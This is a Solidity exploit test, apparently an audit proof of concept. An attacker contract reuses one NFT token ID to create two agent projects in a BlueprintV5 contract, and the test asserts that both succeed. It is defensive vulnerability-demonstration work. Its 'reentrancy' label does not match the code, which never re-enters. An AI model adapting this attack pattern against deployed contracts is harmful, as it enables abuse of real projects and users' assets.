// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../../src/BlueprintV5.sol";

contract AttackerReceiver_9112_L02_r2 {
    BlueprintV5 public bp;
    bytes32 public projA;
    bytes32 public projB;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
        projA = keccak256("projA");
        projB = keccak256("projB");
    }

    function attack(address nft, uint256 tokenId) external {
        bp.createAgentWithNFT(projA, "proposal", address(0), "https://x", tokenId);
        bp.createAgentWithWhitelistUsers(projB, "proposal2", address(0), "https://x", tokenId);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

contract Exploit_9112_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        AttackerReceiver_9112_L02_r2 recv = new AttackerReceiver_9112_L02_r2(blueprint);
        _attacker(address(recv));

        blueprint.addWhitelistAddress(address(recv));
        nft.mint(address(recv), 1);

        vm.startPrank(attacker);
        try recv.attack(address(nft), 1) {
            vm.stopPrank();
            (, bytes32 reqA, ) = blueprint.getProjectInfo(recv.projA());
            (, bytes32 reqB, ) = blueprint.getProjectInfo(recv.projB());
            assertTrue(reqA != 0, "first agent not created");
            assertTrue(reqB != 0, "second agent not created (reentrancy failed)");
        } catch {
            vm.stopPrank();
            assertTrue(false, "attack reverted: no reentrancy vector, guard held");
        }
    }
}

